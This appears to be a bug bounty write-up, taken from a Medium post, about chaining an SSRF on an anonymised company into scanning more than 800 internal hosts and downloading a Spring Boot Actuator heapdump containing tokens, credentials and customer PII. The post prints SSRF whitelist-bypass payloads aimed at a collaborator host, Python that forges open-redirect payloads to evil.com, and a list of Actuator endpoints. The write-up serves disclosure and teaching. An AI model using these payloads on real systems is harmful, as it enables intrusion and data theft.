# From a JS file to 800+ internal services, Spring Boot Actuators Access, etc. (SSRF)

- **Source URL:** https://basu-banakar.medium.com/from-a-js-file-to-800-internal-services-spring-boot-actuators-access-etc-ssrf-53f801d4cba9
- **Fetched from:** https://basu-banakar.medium.com/feed
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15043 (id 15043)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### PART 1 — THE DISCOVERY

It started with a JavaScript file.

While browsing a target's subdomains, I noticed an interesting API call in one of the minified JS bundles. The endpoint was:

/xapi/xxx-service-rest/download-xxx-API-xxx?url=

A GET request with a URL parameter. The server fetches whatever URL you give it and returns the response body. Classic SSRF setup.

My first thought: “There’s no way this works on arbitrary URLs.” And I was right — it didn’t. When I passed example.com, the request hung and eventually timed out.

They had a whitelist. Only \*.target.com domains were allowed.

### Challenge accepted.

### PART 2 — ATTEMPT 1: URL PARSER BYPASS

My first approach was the classic SSRF whitelist bypass. The idea is to make the URL validator see one thing while the HTTP client sees something else. URL parsers across different languages and libraries often disagree on how to interpret the same string.

I tried every trick in the book:

**1. URL credentials abuse:**

[http://target.com@my-collaborator.oastify.com](http://target.com@my-collaborator.oastify.com)

The validator sees “target.com” as the hostname. But technically, everything before @ is the userinfo component. The HTTP client should connect to my-collaborator.oastify.com.

But: Failed to reach the host

**2. Fragment injection:**

[http://my-collaborator.oastify.com#.target.com](http://my-collaborator.oastify.com#.target.com)

The validator’s substring check finds “.target.com” in the URL. But fragments are client-side only — the server should connect to my-collaborator.oastify.com.

But: Failed again

**3. Subdomain nesting:**

[http://target.com.my-collaborator.oastify.com](http://target.com.my-collaborator.oastify.com)

If the validator just checks if “target.com” appears anywhere in the hostname, this passes. But DNS resolves my-collaborator.oastify.com, and the subdomain is just a DNS label.

Yet Another Fail

**Now a series of Failed attempts**

**4. URL-encoded variants:**

[http://target.com%40my-collaborator.oastify.com](http://target.com%40my-collaborator.oastify.com) (%40 = @)

[http://my-collaborator.oastify.com%23.target.com](http://my-collaborator.oastify.com%23.target.com) (%23 = #)

[http://my-collaborator.oastify.com%3F.target.com](http://my-collaborator.oastify.com%3F.target.com) (%3F = ?)

Sometimes URL decoding happens at different layers. The validator might decode, but the HTTP client might not — or vice versa.

**5. Backslash tricks, null bytes, IPv4/IPv6 loopback with fragment:**

[@my](<http://target.com\\\<a href=>)-collaborator.oastify.com”>http://target.com\[@my](http://twitter.com/my)-collaborator.oastify.com

[http://target.com%00@my-collaborator.oastify.com](http://target.com%00@my-collaborator.oastify.com)

[http://127.0.0.1#.target.com](http://127.0.0.1#.target.com)

[http://\[::1\]#.target.com](http://[::1]#.target.com)

I tested 52 variations in total. And 15 of them worked — they triggered outbound DNS lookups and HTTP connection attempts to my Burp Collaborator from the target’s production infrastructure. The whitelist was bypassed at the parser level.

But then reality set in.

The collaborator was on the **public internet**, and the target’s **outbound firewall blocked or heavily throttled connections to external hosts**. Every bypass payload that reached the collaborator resulted in a read timeout on my end. The server was trying to connect, but the response never made it back. The bypass worked in theory, but I couldn’t complete the circuit.

### PART 3 — ATTEMPT 2: OPEN REDIRECT CHAIN

If I couldn’t reach external hosts directly, maybe I could do it indirectly. What if I found an **open redirect** on a legitimate **\*.target.com subdomain**? Then I’d feed the SSRF endpoint a valid \*.target.com URL that 302-redirects to wherever I want. The validator sees \*.target.com. The redirect does the rest.

I started digging through archived URLs. Using gau and waybackurls across all subdomains:

gau - subs target.com | tee gau\_urls.txt

echo "target.com" | waybackurls | tee wayback\_urls.txt

cat gau\_urls.txt wayback\_urls.txt | sort -u > all\_urls.txt

28,000+ unique URLs across about 15 subdomains. While scanning through them, one URL pattern on a subdomain called l.target.com caught my eye:

http://l.target.com/t/click/H4sIAAAAAAAAAI1R0U7CMBT9lybuiTI6hqMzi...

The base64 string starts with “H4sI” — the magic bytes for gzip-compressed data. This was their email click-tracking infrastructure, and the URL parameter was a gzipped, base64-encoded payload.

Decoding it:

import json, gzip, base64

data = 'H4sIAAAAAAAAAI1R0U7CMBT9…'

data = data.replace('-','+').replace('\_','/') + '='

decoded = base64.b64decode(data)

result = gzip.decompress(decoded)

print(json.loads(result))

The decoded payload revealed the internal JSON structure:

```
{
 "v": 1,
 "c": "email",
 "u": "https://dl.target.com/dl/product/...",
 "i": "df4ad403–6e79–4192–9f7d-fa1eb7dd5302",
 "n": "CMZLB8PDNXEJ:NIL:AD:prodImg1:R1;C1",
 "d": "user@gmail.com",
 "ct": "ceryx",
 "ctx": "EM-MAIPUZ48I85YWMO",
 "a": "promo-campaign"
 }
```
The \`”u”\` field holds the destination URL. The server deserializes the payload and issues a 302 redirect to whatever URL \`u\` contains. No domain whitelist. No token validation. No referrer check.

I wrote a quick script to craft arbitrary payloads:

import json, gzip, base64

payload = {

"v": 1,

"c": "email",

"u": "https://evil.com", # attacker-controlled

"i": "x",

"d": "x@x.com",

"ct": "ceryx",

"ctx": "X",

"a": "promo-campaign"

}

compressed = gzip.compress(json.dumps(payload).encode())

encoded = base64.urlsafe\_b64encode(compressed).decode().rstrip("=")

print(f"https://l.target.com/t/click/{encoded}")

Verified with curl:

$ curl -sI "https://l.target.com/t/click/H4sIAOtVYGoC\_zX..."

Response:

HTTP/1.1 302 Found

location: https://evil.com

server: akka-http

Any URL. No questions asked. Even JavaScript and data: URIs worked — the endpoint reflected them unsanitized in the response body. A clean, textbook open redirect on a trusted subdomain.

This was it. I’d feed the SSRF endpoint a crafted l.target.com URL that 302-redirects to my collaborator.

Moment of truth: Failed again

I even prepared a double-redirection chain to defeat any future domain validation on the click-tracker itself:

def make\_payload(target\_url):

payload = {"v":1,"c":"email","u":target\_url,"i":"x",

"d":"x@x.com","ct":"ceryx","ctx":"X","a":"promo"}

c = gzip.compress(json.dumps(payload).encode())

return base64.urlsafe\_b64encode(c).decode().rstrip("=")

\# Second hop → evil.com

hop2 = f”[https://l.target.com/t/click/{make\_payload('https://evil.com')}](<https://l.target.com/t/click/{make_payload('https://evil.com')}>)"

\# First hop → hop2 (both on l.target.com, passes any \*.target.com check)

hop1 = f”[https://l.target.com/t/click/{make\_payload(hop2)}](<https://l.target.com/t/click/{make_payload(hop2)}>)"

print(hop1)

I plugged it into the SSRF:

?url=[https://l.target.com/t/click/{payload\_redirecting\_to\_collaborator](https://l.target.com/t/click/{payload_redirecting_to_collaborator)}

And waited.

Blocked.

Turns out the SSRF endpoint’s HTTP client wasn’t as naive as I’d hoped. It followed the 302 redirect — but then validated the final destination URL against the whitelist too. The initial URL passed because it was on l.target.com. The final URL failed because it pointed to the collaborator. The validation happened at the end of the redirect chain, not at the beginning.

**Verdict: Open redirect works perfectly on its own. But the SSRF endpoint validates post-redirect. Two failures in a row.**

**I was starting to think this SSRF was well-defended. But I was looking at it wrong. The whitelist wasn’t the obstacle. The whitelist was the key.**

### PART 4 — WHAT ACTUALLY WORKED: SUBDOMAINS TO INTERNAL IPs

Here’s what I’d been missing: the whitelist allows any \*.target.com URL. I’d been trying to break out of it. But what if I stayed inside it?

I started enumerating subdomains under target.com — not for open redirects, not for bypass tricks — just looking for anything that resolved to an interesting address. And that’s when I found them.

Several subdomains under target.com had public DNS A records pointing to **10.x.x.x addresses** — private **RFC 1918 IPs**. These were internal services sitting on the corporate network, but they had publicly resolvable DNS names under the main domain. And the SSRF endpoint’s whitelist? It matched \*.target.com. These subdomains were \*.target.com.

When I passed them to the SSRF:

?url=[https://internal-admin.target.com](https://internal-admin.target.com)

?url=[https://api-internal.target.com](https://api-internal.target.com)

?url=[https://service-discovery.target.com](https://service-discovery.target.com)

Each one returned real content. HTML pages. JSON responses. nginx welcome screens. Application dashboards. Error pages with stack traces. I wasn’t bypassing anything. I was using the whitelist exactly as designed — it just so happened that “target.com” included internal services.

Eleven confirmed internal hosts pointing to each unique internal IPs. All discovered through legitimate DNS entries. The SSRF was doing exactly what it was supposed to do: fetch \*.target.com URLs. Nobody considered that \*.target.com included the internal network.

Now I checked if external IPs can also be fetched

Now I checked if Internal IPs can also be fetched (of **internal.target.com** )

**Voila: Big Breakthrough, internal IPs can be reached**

With those 11 IPs, I generated the corresponding /24 CIDR ranges — the network blocks those hosts belonged to. Then I built a scanner that iterated through every host in those ranges across common HTTP and HTTPS ports:

80 → http:// only

443 → https:// only

8000, 8080, 8443, 8888, 9090, 3000, 5000, etc. → both http:// and https://

The scanner had to be smart about timeouts. When no HTTP service was running on a target, the SSRF server would hang trying to connect before eventually giving up. Setting a 4-second cutoff per request let me skip dead hosts quickly while catching live ones that responded within 1–2 seconds. No service = 4 seconds and move on. Service alive = response in under 2 seconds.

After scanning 8 /24 CIDR ranges across thousands of IPs, the results were staggering.

#### **800+ internal hosts responded(That too only few common ports were scanned)**

**Some sample screenshots:**

And many more 800+ Internal Web Services!!!!!!

#### It's time to dig to the core: But why?????

At this point, I had access to 800+ internal services. Many researchers would have stopped here and submitted the report. Access to internal infrastructure from an external endpoint — that’s a solid finding on its own.

But here’s the uncomfortable truth about bug bounty programs: without proof of impact on confidentiality, integrity, or availability (the CIA triad), an SSRF that “reaches internal hosts” often gets downgraded to High/Medium; I’ve seen it happen. The triager reads “SSRF to internal IPs” and thinks: “Okay, they can see an nginx welcome page. So what?”

“Internal network access” sounds critical to us. To a triager buried in a queue of 200 reports, it sounds like a screenshot error page. They need to see what an attacker would actually do with this access. They need to see the chain.

So I didn’t stop at 800+. I needed to prove that this SSRF could compromise the confidentiality of production data, affect the integrity of internal systems, and threaten the availability of critical services. I needed to show that this wasn’t just a window into the network — it was a door.

That’s why I went hunting for what was actually running on those 800+ hosts. And that’s when things escalated fast.

### PART 5 — WHAT WAS RUNNING INSIDE

The responses painted a detailed picture of their internal infrastructure:

Dashboards and Admin Panels:

- Cockpit Dashboard (internal monitoring)

- Kafka Manager (Apache Kafka cluster admin)

- Apache Solr Admin panel

- Atlassian Confluence

Infrastructure Services:

- Multiple Elasticsearch clusters with different names

- VictoriaMetrics instances (vmagent and vmselect)

- Swagger UI on several hosts exposing API documentation

- Prometheus metrics endpoints

- nginx servers with welcome pages and various error states

Applications:

- Device Farm Service

- Video Generation Service

- VM Controller API

- REST APIs with HAL-compliant responses

- Sign-in pages for internal authentication portals

#### **Here is the most interesting part**

I saw some error messages from the internal webapps, most of the error messages were related to **Java**. It was clear that **Java** and **Spring** were the dominant tech stack. Error responses contained telltale signatures:

javax.ws.rs.NotFoundException

org.springframework.boot

HikariCP connection pool

{"errorCode":404,"errorMessage":"HTTP 404 Not Found"}

These error patterns pointed to Spring Boot applications everywhere. And Spring Boot applications often expose Actuator endpoints.

### PART 6 — SPRING BOOT ACTUATOR HUNTING

Spring Boot Actuator is a set of production-ready endpoints that expose operational information about a running application. When left unsecured, they’re a goldmine.

I took all 800+ responsive hosts and tested them against 16 common Actuator endpoints:

/actuator

/actuator/health

/actuator/info

/actuator/env

/actuator/mappings

/actuator/metrics

/actuator/beans

/actuator/configprops

/actuator/loggers

/actuator/heapdump

/actuator/threaddump

/actuator/conditions

/actuator/gateway/routes

/actuator/sessions

/actuator/caches

/actuator/scheduledtasks

21 hosts returned real Actuator data. Three of them were wide open.

The first host exposed its full bean graph, thread dump , and configuration properties — including GCP resource generator settings and what appeared to be golden image configurations.

The second host was even worse — beans, auto-configuration conditions, full thread dump, all REST endpoint mappings, and config properties.

But the third host was the jackpot.

### PART 7 — THE xxx APPLICATION

One host stood out from the rest. Its /actuator/info endpoint revealed:

{

“build”: {

“artifact”: “xxx”,

“name”: “xxx”,

“version”: “1.0.0-SNAPSHOT”,

“group”: “com.targetcorp”

}

}

xxx. A production Spring Boot application running on the internal network. And every Actuator endpoint was accessible:

/actuator/env — All environment variables. AWS keys, GCP config, database connection strings, service URLs, passwords (masked with \*\*\*\*\*\*).

/actuator/beans — Every Spring bean in the application context, with class names, scope, dependencies, and wiring. The full architecture of the application.

/actuator/mappings — Every REST endpoint, every controller method, every request mapping. A complete API map.

/actuator/conditions — Auto-configuration conditions, showing which features were enabled, which were disabled, and why. Feature flags, deployment mode, environment type.

/actuator/scheduledtasks — Cron expressions and scheduled job targets, revealing batch processing schedules.

/actuator/caches — User session caches, including structures named userSessions and userGrocerySessions.

/actuator/health — Database connection health check showing MySQL was up, disk space at 315GB with 56GB free.

And then there was /actuator/heapdump.

### PART 8 — THE HEAP DUMP

The heapdump endpoint returns the entire JVM heap as a binary HPROF file. This is a snapshot of every object in memory at the moment of the request — every string, every connection, every token, every cached response.

I downloaded it. 333 megabytes.

Opening it and it revealed what you’d expect from a production application’s memory — and much more than anyone would want exposed.

### PART 9 — WHAT THE HEAP REVEALED

**AUTHENTICATION TOKENS**

Six or more active user-facing JWT tokens issued by the authentication system. These tokens had broad scopes covering user management, login, content management, services, and customer data systems. A token with these scopes could read and write user account data, access customer details, manage xxx information, and more.

Session cookies — the at (access token), rt (refresh token), and sn (session) cookies — with 180-day expiry and the domain set to .target.com. These were live, valid sessions.

**API KEYS**

Hardcoded API keys for internal services were sitting in memory as plain strings:

**DATABASE AND INFRASTRUCTURE**

A production MySQL JDBC connection string:

jdbc:mysql://master.central-qe-xxx-prod.prod.internal.target.com:3306/xxx

?useSSL=false

These were not environment variable names or placeholder references. These were the actual runtime values stored as Java String objects in the heap.

**INTERNAL SERVICE TOPOLOGY**

Over 500 debug log payloads were cached in JVM memory containing complete request/response cycles. From these, every internal service xxx communicated with was mapped:

Each entry included connection pool sizes, timeouts, and operational configuration. The complete service mesh was laid bare.

**CUSTOMER DATA**

The debug log payloads also contained actual customer information — not test data, not synthetic records, but real PII from live API calls:

Account IDs followed by hex strings

Customer names and email addresses ([@target](http://twitter.com/target).com domains)

Mobile phone numbers

Full physical addresses with pincodes

GPS coordinates (latitude and longitude)

Membership tiers (VIP, Classic, Premium)

Device information including OS versions and app variants

500+ such records were present in the cached debug payloads.

These debug logs were never meant to leave the application. They were in-memory objects from NPS (Net Promoter Score) tracking — a customer feedback system that was caching full API request and response data. Every field that passed through the NPS pipeline was preserved in the heap.

And Many Moreeeee!!!!!!!!!!!!

### PART 10 — THE FULL CHAIN

Let me walk through what just happened:

1\. A JavaScript file revealed a hidden API endpoint with a url parameter.

2\. The endpoint had a \*.target.com whitelist. That was bypassed using URL parser confusion techniques.

3\. The whitelist itself became the entry point — internal services had DNS records under the allowed domain.

4\. Those internal IPs were used to generate CIDR ranges and scan the entire internal network.

5\. 800+ internal hosts were discovered, ranging from monitoring dashboards to database clusters to admin panels.

6\. Error responses revealed widespread Spring Boot usage, prompting Actuator endpoint enumeration.

7\. Three production hosts had fully open Actuator endpoints, including /actuator/heapdump.

8\. A 333MB heap dump was downloaded from the xxx application.

9\. The heap dump exposed: live JWT tokens, API keys, production database credentials, Redis cluster details, Pulsar message broker configuration, AWS and GCP cloud credentials, 15 additional configuration secrets, the complete internal service topology, and 500+ customer PII records.

All from a single GET request with a URL parameter.

### So that’s it.

**Follow me on :**

Twitter : [https://twitter.com/basu\_banakar](https://twitter.com/basu_banakar)

Instagram: [https://instagram.com/basu\_banakar](https://instagram.com/basu_banakar)

LinkedIn: [https://www.linkedin.com/in/basubanakar/](https://www.linkedin.com/in/basubanakar/)
